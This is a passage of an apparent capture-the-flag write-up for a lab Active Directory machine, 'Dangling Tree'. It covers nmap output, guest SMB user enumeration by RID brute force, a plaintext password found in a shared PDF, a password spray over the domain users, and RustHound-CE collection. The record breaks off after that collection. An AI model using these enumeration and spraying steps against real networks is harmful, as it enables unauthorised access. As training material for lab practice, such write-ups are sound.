| bfYHNu8PDPGWgeNhzYSSCNbeHVfx/qp474ITfIwMY2DxJBcbXLFFKgFsawKi7Aza
| bsFq16tMSTcQjRrJaXaB9yDKry57lwtGAlRJaVzQXZ4lW49eYcwJC5fHIOAftCZ/
| 0VYS8H7TR9+2e2m/UY83JX965+fmVbh5VfFPhKgow5clTLDE2cJ2i1RLMwaRCHSn
| kWYFWuhlBHD3YGNMlXILXF32w2WbeJCLGIQV8o8KUTbKOBRoAwaV35bsECanZ+sI
| l1m1fqiq7Bruu+ftv7dP9dOHW0ZFnXeMWW4UAo/JGdY0AlHd/P3quZkEQv+OP3IT
| wbON87Eu+ImljefcU5kALJZCGWIBpNBowe490QkpoLwPiG9WXqgWkf/JBMYy
|_-----END CERTIFICATE-----
3389/tcp  open  ms-wbt-server syn-ack ttl 127
| rdp-ntlm-info: 
|   Target_Name: DANGLINGTREE
|   NetBIOS_Domain_Name: DANGLINGTREE
|   NetBIOS_Computer_Name: DC
|   DNS_Domain_Name: danglingtree.htb
|   DNS_Computer_Name: dc.danglingtree.htb
|   DNS_Tree_Name: danglingtree.htb
|   Product_Version: 10.0.26100
|_  System_Time: 2026-11-26T10:16:47+00:00
| ssl-cert: Subject: commonName=dc.danglingtree.htb
| Issuer: commonName=dc.danglingtree.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-11-25T10:07:54
| Not valid after:  2027-05-27T10:07:54
| MD5:     518a f1ab 43e2 ad89 e86b f946 755f a69a
| SHA-1:   9f08 c39f a7d3 64a0 a37a 5146 cc49 bc54 5139 4e85
| SHA-256: f518 c632 59bd 1a89 8cab 03ea 7fb5 7b05 a49e a498 05c6 07fd 024a 892f a64b 66e3
| -----BEGIN CERTIFICATE-----
| MIIC6jCCAdKgAwIBAgIQZat/OLm2dKxD4SQy6TG1IjANBgkqhkiG9w0BAQsFADAe
| MRwwGgYDVQQDExNkYy5kYW5nbGluZ3RyZWUuaHRiMB4XDTI2MTEyNTEwMDc1NFoX
| DTI3MDUyNzEwMDc1NFowHjEcMBoGA1UEAxMTZGMuZGFuZ2xpbmd0cmVlLmh0YjCC
| ASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBAMNlgqHqCJv3LX++DKjZbuhV
| n1peSCYMSG9CjcZIXJiPSrY7ttyEO8lqpFyjGELlK+zGRVmglVxwU+gyc3JC8EKN
| FbkG0q88+gYY7ZnFhFHrEjQ3smE2N4LsPGeaBdI0vR9rvllpH7KBehdi1lNnDXPs
| QFk9xF2TKK6w00uWhPGDo527uhkAF4ST2jGjke0pLih0heBWbgOqQrcq7l0pD2Tu
| 6QXN3FsomL3sIsircL/IJ0DGRm0HtekRcPLrnUC0FlEjUmWH67mBryLRjzyn/x9Y
| h3v5Bo1V/sxOMcuRNhfSoHdgZkJOKPwRYVXNsqmpeJylHIc0LO5b4NadGxwq1Y0C
| AwEAAaMkMCIwEwYDVR0lBAwwCgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQwMA0GCSqG
| SIb3DQEBCwUAA4IBAQAGznB1xnwZfN2bp4971s70FS2ghk+038FawHbZnyiMzWsK
| rimH5tsjv8NVcZfC5tBIws7RYAQkSC6UfNiESehM2Jh8fyJ0fVRKI32W4IWx5Wpu
| bX86seCL0XSjS5Z8n4EFBH721huOhEC+kB4oEZlDTOVM7Alc/iLri0HGG8Cgh9SY
| jpa0dIYXtHlFWAN2GwwqS6La/3ExsgoEnx3bjbmAQ2PZOV0J5J69JbT2sYQv3h2D
| bfLDIRuFcRTPA8+BHDmc3Z5QTymnK3aYRlxjrTzE3WwL/5gTTfrYbLPK/pWAgw7Y
| n1Fm5oAFIhSSXKVTxmM1kav9giENB01HkIAuRATT
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
6600/tcp  open  ssl/mshvlm?   syn-ack ttl 127
| fingerprint-strings: 
|   GetRequest: 
|     HTTP/1.1 403 Forbidden
|     Connection: close
|     Date: Thu, 26 Nov 2026 10:15:14 GMT
|     Cache-Control: no-store
|     Cache-Control: max-age=0
|     Pragma: no-cache
|     Set-Cookie: .AspNetCore.Antiforgery.7Eyhia2WOxE=CfDJ8EbKt7KxvFNAkDS8cEvna4sb6xeXrEXPD6puTg2Pm9RdBeizHUs9a5eHE5Id6rDNQtlq4Lx0ZAIJN6GeT83aVMxGs34ynpTjrz6ch884tuMgGEIykZ468y9VK_bRkDB5bfCYY1npIRfg-kGBLNlG_0o; path=/; secure; samesite=none; Partitioned
|     Set-Cookie: WAC-SESSION=a7b5b2db97b644d6ad0ac1c195c941d3; expires=Fri, 27 Nov 2026 10:15:15 GMT; path=/; secure; samesite=lax; httponly
|     Set-Cookie: WAC-TOKEN=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=/
|     Set-Cookie: WAC-AAD=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=/
|     Set-Cookie: XSRF-TOKEN=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=/
|     Strict-Transport-Security: max-age=5184000; includeSubDomains; preload
|     <!DOCTYPE html>
|     <html lang="en" xmlns="http://www.w3.org/1999/xhtml">
|     <head
|   HTTPOptions: 
|     HTTP/1.1 403 Forbidden
|     Connection: close
|     Date: Thu, 26 Nov 2026 10:15:15 GMT
|     Cache-Control: no-store
|     Cache-Control: max-age=0
|     Pragma: no-cache
|     Set-Cookie: .AspNetCore.Antiforgery.7Eyhia2WOxE=CfDJ8EbKt7KxvFNAkDS8cEvna4uDUt363me9MwKurl5IeXKgdGZe_5Jw57_b2tjftwf5sMhuvet_3j8XtwDYdqqEKwUXjx04YsokysHX-1Nqoa2m5LpP68TYBMWTJxCw7gATMGlWDuVssRLDyX9UQAtf6-0; path=/; secure; samesite=none; Partitioned
|     Set-Cookie: WAC-SESSION=e29a1e2ef0fe4f5c879a1d7334cd219f; expires=Fri, 27 Nov 2026 10:15:15 GMT; path=/; secure; samesite=lax; httponly
|     Set-Cookie: WAC-TOKEN=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=/
|     Set-Cookie: WAC-AAD=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=/
|     Set-Cookie: XSRF-TOKEN=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=/
|     Strict-Transport-Security: max-age=5184000; includeSubDomains; preload
|     <!DOCTYPE html>
|     <html lang="en" xmlns="http://www.w3.org/1999/xhtml">
|_    <head
| tls-alpn: 
|   h2
|_  http/1.1
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=dc.danglingtree.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:dc.danglingtree.htb
| Issuer: commonName=danglingtree-DC-CA/domainComponent=danglingtree
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-03-26T05:41:20
| Not valid after:  2027-03-26T05:41:20
| MD5:     7f8b 9a97 773d e83d 981a f9cd 1cc7 f0ad
| SHA-1:   57db 0c74 fcba 80b5 4d4e 55d6 efec eb60 4506 6b05
| SHA-256: c808 12fe 9f1a b25a aac7 89ce 31ac 813f a01d dd06 a68a 0282 238a f1d5 81bd c797
| -----BEGIN CERTIFICATE-----
| MIIHSjCCBTKgAwIBAgITHgAAAANTkcVIb02hQgAAAAAAAzANBgkqhkiG9w0BAQsF
| ADBQMRMwEQYKCZImiZPyLGQBGRYDaHRiMRwwGgYKCZImiZPyLGQBGRYMZGFuZ2xp
| bmd0cmVlMRswGQYDVQQDExJkYW5nbGluZ3RyZWUtREMtQ0EwHhcNMjYwMzI2MDU0
| MTIwWhcNMjcwMzI2MDU0MTIwWjAeMRwwGgYDVQQDExNkYy5kYW5nbGluZ3RyZWUu
| aHRiMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEApiqCCMCQbZ+M44Jx
| 5HiS1EXpeRiLF9VG+t4gQBJ3UdM920w1gEFAVkxpUTfj65Rg/ec26S1HxrsJXWCV
| LB3rVMzNcpvTMiWF9mkDwtGeafhU+SCwHNLUbvYkoAiEClUN8TCYeO3Fr43/2vnh
| +7sIUGXdBQDWgpYSf+c3cUonN70phYbY2TIsn50F41qY7V+2KbUkaNvvVbX1xnun
| DN15hokgZMPlO81RvXmuwwvOncyIOLd0QLIzMvrE2/B6zfoP8/MMbCkP2OshxwgO
| KjZa/stMlQJ2OLWMpi3QTpnsvnZpKivDengJyJgFMwtfcrKka+ddh6AqaOHP3P+C
| 7K58CQIDAQABo4IDTTCCA0kwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBhAGkAbgBD
| AG8AbgB0AHIAbwBsAGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggrBgEFBQcD
| ATAOBgNVHQ8BAf8EBAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG9w0DAgIC
| AIAwDgYIKoZIhvcNAwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQMEAS0wCwYJ
| YIZIAWUDBAECMAsGCWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0DBzAdBgNV
| HQ4EFgQUziYGgiq/pshU0Sj3CI14I1mbG8UwHwYDVR0jBBgwFoAUguG/Bzw1Cx5J
| FNMx4ICaKT9NHvUwgdAGA1UdHwSByDCBxTCBwqCBv6CBvIaBuWxkYXA6Ly8vQ049
| ZGFuZ2xpbmd0cmVlLURDLUNBLENOPWRjLENOPUNEUCxDTj1QdWJsaWMlMjBLZXkl
| MjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPWRhbmds
| aW5ndHJlZSxEQz1odGI/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29i
| amVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHJBggrBgEFBQcBAQSBvDCB
| uTCBtgYIKwYBBQUHMAKGgalsZGFwOi8vL0NOPWRhbmdsaW5ndHJlZS1EQy1DQSxD
| Tj1BSUEsQ049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049
| Q29uZmlndXJhdGlvbixEQz1kYW5nbGluZ3RyZWUsREM9aHRiP2NBQ2VydGlmaWNh
| dGU/YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0aW9uQXV0aG9yaXR5MD8GA1Ud
| EQQ4MDagHwYJKwYBBAGCNxkBoBIEEDq+sABwNwVEvZzuNTouAOCCE2RjLmRhbmds
| aW5ndHJlZS5odGIwTQYJKwYBBAGCNxkCBEAwPqA8BgorBgEEAYI3GQIBoC4ELFMt
| MS01LTIxLTQyMjAyMzgzMzItNTcwMjM3MjgtMTEyOTExMDY0Ni0xMDAwMA0GCSqG
| SIb3DQEBCwUAA4ICAQCDrFs2CE5wk0ob6FYZOealIlCmVjq++jNtAh8I5t2/Ycg9
| Do4QSI8SB4zxbaN96M/d2czUUHQFWFe7v5t7ClYvqfvoo92Se/Xnm0Ax05P28JBb
| t6sC8tAWPF1poqLvStZQO/uci3C50kHgs7h/lolS90/xijQ/aJiTNiV76f5hnP+t
| U3vT2X4i1W7BvVxwTurORpPcmdfdAj4Zh9JEpB9Fb9OVAyvOh/ieHk5o7WhPsL2v
| p/yZmP1Meru/h8WXp8BGaJkOgJYwOOdsr8g/WP6gZ2iix2ZZYGVmFzHqPAmpCdOC
| oE3vTdhcBNL5oRC2rvb5ylatshnZKnIlgWmG2FqQzT7iPXTSh6CvGKLNHRO9CLnu
| Dwr6p3DU4reXxZK9Yv/N+Xf7pXvKk0Ylx1VnIeMLcv0qxFEZ+Aut3TKQDqDYtGwF
| 2CXEs7TshCeWbot+ugCjYXE5Y8VcjnLGTQC+MnbgkN0vTiFSK4PLu8s/yAwMVtIS
| qBCVH+y8IgtqbYPTPFbZur14TgNr2cc4veJHSwi1OqgXcYXd60Z38GinaB1oGdQ8
| D25ebTYV8XEJABAIvfA8iCPYgpbvAb7B/TfxR2s6nUkZhcxHrqGc0sNz3Rh1wBEJ
| iVphr24G/+M2zbQus0G5FZJeAxMpEbogs6PI9EUwa0w2qKqYGI2+tv5mNVrldA==
|_-----END CERTIFICATE-----
9389/tcp  open  mc-nmf        syn-ack ttl 127 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49679/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49681/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49688/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49689/tcp open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
49698/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49706/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49746/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49760/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
2 services unrecognized despite returning data. If you know the service/version, please submit the following fingerprints at https://nmap.org/cgi-bin/submit.cgi?new-service :
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port3389-TCP:V=7.98%I=7%D=11/26%Time=6B07A42F%P=x86_64-pc-linux-gnu%r(T
SF:erminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x02
SF:\0\0\0");
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port6600-TCP:V=7.98%T=SSL%I=7%D=11/26%Time=6B07A43C%P=x86_64-pc-linux-g
SF:nu%r(GetRequest,2000,"HTTP/1\.1\x20403\x20Forbidden\r\nConnection:\x20c
SF:lose\r\nDate:\x20Thu,\x2026\x20Nov\x202026\x2010:15:14\x20GMT\r\nCache-
SF:Control:\x20no-store\r\nCache-Control:\x20max-age=0\r\nPragma:\x20no-ca
SF:che\r\nSet-Cookie:\x20\.AspNetCore\.Antiforgery\.7Eyhia2WOxE=CfDJ8EbKt7
SF:KxvFNAkDS8cEvna4sb6xeXrEXPD6puTg2Pm9RdBeizHUs9a5eHE5Id6rDNQtlq4Lx0ZAIJN
SF:6GeT83aVMxGs34ynpTjrz6ch884tuMgGEIykZ468y9VK_bRkDB5bfCYY1npIRfg-kGBLNlG
SF:_0o;\x20path=/;\x20secure;\x20samesite=none;\x20Partitioned\r\nSet-Cook
SF:ie:\x20WAC-SESSION=a7b5b2db97b644d6ad0ac1c195c941d3;\x20expires=Fri,\x2
SF:027\x20Nov\x202026\x2010:15:15\x20GMT;\x20path=/;\x20secure;\x20samesit
SF:e=lax;\x20httponly\r\nSet-Cookie:\x20WAC-TOKEN=;\x20expires=Thu,\x2001\
SF:x20Jan\x201970\x2000:00:00\x20GMT;\x20path=/\r\nSet-Cookie:\x20WAC-AAD=
SF:;\x20expires=Thu,\x2001\x20Jan\x201970\x2000:00:00\x20GMT;\x20path=/\r\
SF:nSet-Cookie:\x20XSRF-TOKEN=;\x20expires=Thu,\x2001\x20Jan\x201970\x2000
SF::00:00\x20GMT;\x20path=/\r\nStrict-Transport-Security:\x20max-age=51840
SF:00;\x20includeSubDomains;\x20preload\r\n\r\n<!DOCTYPE\x20html>\r\n<html
SF:\x20lang=\"en\"\x20xmlns=\"http://www\.w3\.org/1999/xhtml\">\r\n\r\n<he
SF:ad")%r(HTTPOptions,2000,"HTTP/1\.1\x20403\x20Forbidden\r\nConnection:\x
SF:20close\r\nDate:\x20Thu,\x2026\x20Nov\x202026\x2010:15:15\x20GMT\r\nCac
SF:he-Control:\x20no-store\r\nCache-Control:\x20max-age=0\r\nPragma:\x20no
SF:-cache\r\nSet-Cookie:\x20\.AspNetCore\.Antiforgery\.7Eyhia2WOxE=CfDJ8Eb
SF:Kt7KxvFNAkDS8cEvna4uDUt363me9MwKurl5IeXKgdGZe_5Jw57_b2tjftwf5sMhuvet_3j
SF:8XtwDYdqqEKwUXjx04YsokysHX-1Nqoa2m5LpP68TYBMWTJxCw7gATMGlWDuVssRLDyX9UQ
SF:Atf6-0;\x20path=/;\x20secure;\x20samesite=none;\x20Partitioned\r\nSet-C
SF:ookie:\x20WAC-SESSION=e29a1e2ef0fe4f5c879a1d7334cd219f;\x20expires=Fri,
SF:\x2027\x20Nov\x202026\x2010:15:15\x20GMT;\x20path=/;\x20secure;\x20same
SF:site=lax;\x20httponly\r\nSet-Cookie:\x20WAC-TOKEN=;\x20expires=Thu,\x20
SF:01\x20Jan\x201970\x2000:00:00\x20GMT;\x20path=/\r\nSet-Cookie:\x20WAC-A
SF:AD=;\x20expires=Thu,\x2001\x20Jan\x201970\x2000:00:00\x20GMT;\x20path=/
SF:\r\nSet-Cookie:\x20XSRF-TOKEN=;\x20expires=Thu,\x2001\x20Jan\x201970\x2
SF:000:00:00\x20GMT;\x20path=/\r\nStrict-Transport-Security:\x20max-age=51
SF:84000;\x20includeSubDomains;\x20preload\r\n\r\n<!DOCTYPE\x20html>\r\n<h
SF:tml\x20lang=\"en\"\x20xmlns=\"http://www\.w3\.org/1999/xhtml\">\r\n\r\n
SF:<head");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|2012|2016 (88%)
OS CPE: cpe:/o:microsoft:windows_server_2022 cpe:/o:microsoft:windows_server_2012:r2 cpe:/o:microsoft:windows_server_2016
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Microsoft Windows Server 2022 (88%), Microsoft Windows Server 2012 R2 (85%), Microsoft Windows Server 2016 (85%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.98%E=4%D=11/26%OT=53%CT=%CU=%PV=Y%DS=2%DC=T%G=N%TM=6B07A4C1%P=x86_64-pc-linux-gnu)
SEQ(SP=105%GCD=1%ISR=109%TI=I%II=I%SS=S%TS=A)
SEQ(SP=F5%GCD=1%ISR=FE%TI=I%TS=A)
OPS(O1=M542NW8ST11%O2=M542NW8ST11%O3=M542NW8NNT11%O4=M542NW8ST11%O5=M542NW8ST11%O6=M542ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFFF)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M542NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=Y%DFI=N%TG=80%CD=Z)

Uptime guess: 0.007 days (since Thu Nov 26 03:07:26 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=261 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-11-26T10:16:49
|_  start_date: N/A
|_clock-skew: mean: 7h00m06s, deviation: 0s, median: 7h00m06s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 12250/tcp): CLEAN (Timeout)
|   Check 2 (port 29551/tcp): CLEAN (Timeout)
|   Check 3 (port 30475/udp): CLEAN (Timeout)
|   Check 4 (port 49031/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked

TRACEROUTE (using port 443/tcp)
HOP RTT      ADDRESS
1   91.66 ms 10.10.16.1
2   91.73 ms 10.129.218.199

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu Nov 26 03:17:21 2026 -- 1 IP address (1 host up) scanned in 264.65 seconds
```

adding the hostnames to local host file to locally resolved by the dns
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ cat /etc/hosts | grep -E "10.129.218.199"
10.129.218.199  danglingtree.htb dc.danglingtree.htb
```

updating the clock-skew
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ sudo ntpdate 10.129.218.199
2026-11-26 10:20:51.419912 (+0000) +25206.828638 +/- 0.017691 10.129.218.199 s1 no-leap
CLOCK: time stepped by 25206.828638
```
### Web Enumeration

### Port 80

![Dangling Tree screenshot 01](../../assets/images/dangling-tree-01.png)

Nothing specific on this port
## Port 443

Nothing specific on this port
![Dangling Tree screenshot 02](../../assets/images/dangling-tree-02.png)

## Smb Enumeration

`Guest` account is enabled which means we can enumerate the users with `--rid-brute `force and we can the save the users in an file
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ nxc smb 10.129.218.199  -u 'guest' -p '' --rid-brute 20000 | grep SidTypeUser | cut -d'\' -f2 | cut -d' ' -f1 | tee username.txt
Administrator
Guest
krbtgt
DC$
jake.h
svc_mail
noah.b
alex.o
anderson.w
```

we can see the guest account have `READ` access to non-default share `IT`
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ nxc smb 10.129.218.199 -u 'guest' -p '' --shares
SMB         10.129.218.199  445    DC               [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC) (domain:danglingtree.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.218.199  445    DC               [+] danglingtree.htb\guest: 
SMB         10.129.218.199  445    DC               [*] Enumerated shares
SMB         10.129.218.199  445    DC               Share           Permissions     Remark
SMB         10.129.218.199  445    DC               -----           -----------     ------
SMB         10.129.218.199  445    DC               ADMIN$                          Remote Admin
SMB         10.129.218.199  445    DC               C$                              Default share
SMB         10.129.218.199  445    DC               IPC$            READ            Remote IPC
SMB         10.129.218.199  445    DC               IT              READ            
SMB         10.129.218.199  445    DC               NETLOGON                        Logon server share 
SMB         10.129.218.199  445    DC               SYSVOL                          Logon server share 
```

From then enumeration we found an  pdf `DanglingTree_RoE_Assessment.pdf` with credentials
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ smbclient -U 'guest' \\\\10.129.218.199\\IT
Password for [WORKGROUP\guest]:
Try "help" to get a list of possible commands.
smb: \> LS
  .                                   D        0  Sun Apr  5 02:05:09 2026
  ..                                  D        0  Sun Apr  5 01:57:30 2026
  Security                            D        0  Sun Apr  5 02:05:20 2026

                7062015 blocks of size 4096. 2272711 blocks available
smb: \> cd Security\
smb: \Security\> LS
  .                                   D        0  Sun Apr  5 02:05:20 2026
  ..                                  D        0  Sun Apr  5 02:05:09 2026
  DanglingTree_RoE_Assessment.pdf      A    28905  Sat Apr  4 16:50:23 2026

                7062015 blocks of size 4096. 2272598 blocks available
smb: \Security\> get DanglingTree_RoE_Assessment.pdf 
getting file \Security\DanglingTree_RoE_Assessment.pdf of size 28905 as DanglingTree_RoE_Assessment.pdf (93.8 KiloBytes/sec) (average 93.8 KiloBytes/sec)
smb: \Security\> exit
```
![Dangling Tree screenshot 03](../../assets/images/dangling-tree-03.png)

`anderson.w : R3dT3am@Acc3ss#01`

nothing seems to work tried kerberoasting , asreproasting and credential spray nothing seems to work
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ nxc ldap 10.129.218.199  -u 'username.txt' -p "R3dT3am@Acc3ss#01" --continue-on-success
LDAP        10.129.218.199  389    DC               [*] Windows 11 / Server 2025 Build 26100 (name:DC) (domain:danglingtree.htb) (signing:Enforced) (channel binding:Never) 
LDAP        10.129.218.199  389    DC               [-] danglingtree.htb\Administrator:R3dT3am@Acc3ss#01 
LDAP        10.129.218.199  389    DC               [-] danglingtree.htb\Guest:R3dT3am@Acc3ss#01 
LDAP        10.129.218.199  389    DC               [-] danglingtree.htb\krbtgt:R3dT3am@Acc3ss#01 
LDAP        10.129.218.199  389    DC               [-] danglingtree.htb\DC$:R3dT3am@Acc3ss#01 
LDAP        10.129.218.199  389    DC               [-] danglingtree.htb\jake.h:R3dT3am@Acc3ss#01 
LDAP        10.129.218.199  389    DC               [-] danglingtree.htb\svc_mail:R3dT3am@Acc3ss#01 
LDAP        10.129.218.199  389    DC               [-] danglingtree.htb\noah.b:R3dT3am@Acc3ss#01 
LDAP        10.129.218.199  389    DC               [-] danglingtree.htb\alex.o:R3dT3am@Acc3ss#01 
LDAP        10.129.218.199  389    DC               [+] danglingtree.htb\anderson.w:R3dT3am@Acc3ss#01 
```

we could further enumerate on bloodhound

```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree/BH]
└─$ rusthound-ce -d danglingtree.htb -u anderson.w -p 'R3dT3am@Acc3ss#01' --ldapfqdn dc.danglingtree.htb -n 10.129.218.199 -z --ldaps
---------------------------------------------------
Initializing RustHound-CE at 10:46:53 on 11/26/26
Version 2.5.52 powered by @g0h4n_0
---------------------------------------------------

[2026-11-26T10:46:53Z INFO  rusthound_ce::args] Verbosity level: Info
[2026-11-26T10:46:53Z INFO  rusthound_ce::args] Collection method: All
[2026-11-26T10:46:53Z INFO  rusthound_ce::args] Domain: "danglingtree.htb"
[2026-11-26T10:46:53Z INFO  rusthound_ce::args] Username: Some("anderson.w")
[2026-11-26T10:46:53Z INFO  rusthound_ce::args] Output path: "./"
[2026-11-26T10:46:53Z INFO  rusthound_ce::args] Transport: Ldap
[2026-11-26T10:46:53Z INFO  rusthound_ce::transport::ldap] Connected to DANGLINGTREE.HTB Active Directory on LDAP!
[2026-11-26T10:46:53Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-11-26T10:46:56Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext CN=Schema,CN=Configuration,DC=danglingtree,DC=htb
[2026-11-26T10:46:56Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-11-26T10:46:57Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=danglingtree,DC=htb
[2026-11-26T10:46:57Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-11-26T10:46:57Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=DomainDnsZones,DC=danglingtree,DC=htb
[2026-11-26T10:46:57Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-11-26T10:46:57Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=ForestDnsZones,DC=danglingtree,DC=htb
[2026-11-26T10:46:57Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-11-26T10:47:00Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext CN=Configuration,DC=danglingtree,DC=htb
[2026-11-26T10:47:00Z INFO  rusthound_ce::api] Starting the Active Directory objects parsing...
⠄ Parsing Active Directory objects: 47%                                                                                                                                               [2026-11-26T10:47:00Z INFO  rusthound_ce::objects::enterpriseca] Found 14 enabled certificate templates                                                                               
[2026-11-26T10:47:00Z INFO  rusthound_ce::api] Parsing Active Directory objects finished!
[2026-11-26T10:47:00Z INFO  rusthound_ce::json::checker] Starting checker to replace some values...
[2026-11-26T10:47:00Z INFO  rusthound_ce::json::checker] Checking and replacing some values finished!
[2026-11-26T10:47:00Z INFO  rusthound_ce::modules::session] [sessions] 0 active target(s) after expiry/enabled filter
[2026-11-26T10:47:00Z INFO  rusthound_ce::modules::session] [sessions] 0 session(s) enumerated in total across 0 host(s)
[2026-11-26T10:47:00Z INFO  rusthound_ce::modules] Starting ESC8 web enrollment probe on 1 CA(s)...
[2026-11-26T10:47:05Z INFO  rusthound_ce::modules::gpo::sysvol] [gpo] collected directives from 1 GPO(s) on dc.danglingtree.htb SYSVOL
[2026-11-26T10:47:05Z INFO  rusthound_ce::modules] [gpo] mapping 1 GPO(s) to GPOChanges / UserRights
[2026-11-26T10:47:05Z INFO  rusthound_ce::modules::localgroup] [localgroups] 0 active target(s) after expiry/enabled filter
[2026-11-26T10:47:05Z INFO  rusthound_ce::modules::localgroup] [localgroups] 0 edge(s) across 0 host(s)
[2026-11-26T10:47:05Z INFO  rusthound_ce::modules::webclient] [webclient] 0 active target(s) after expiry/enabled filter
[2026-11-26T10:47:05Z INFO  rusthound_ce::modules::registry] [careg] reading CA registry over MS-RRP on 1 of 1 CA(s)
[2026-11-26T10:47:10Z INFO  rusthound_ce::modules::registry] [careg] EditFlags collected on 1 CA(s)
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 2 users parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 41 groups parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 1 computers parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 3 ous parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 1 domains parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 2 gpos parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 75 containers parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 1 ntauthstores parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 1 aiacas parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 1 rootcas parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 1 enterprisecas parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 33 certtemplates parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 3 issuancepolicies parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 1 sites parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] 1 siteservers parsed!
[2026-11-26T10:47:10Z INFO  rusthound_ce::json::maker::common] .//20261126104710_danglingtree-htb_rusthound-ce.zip created!

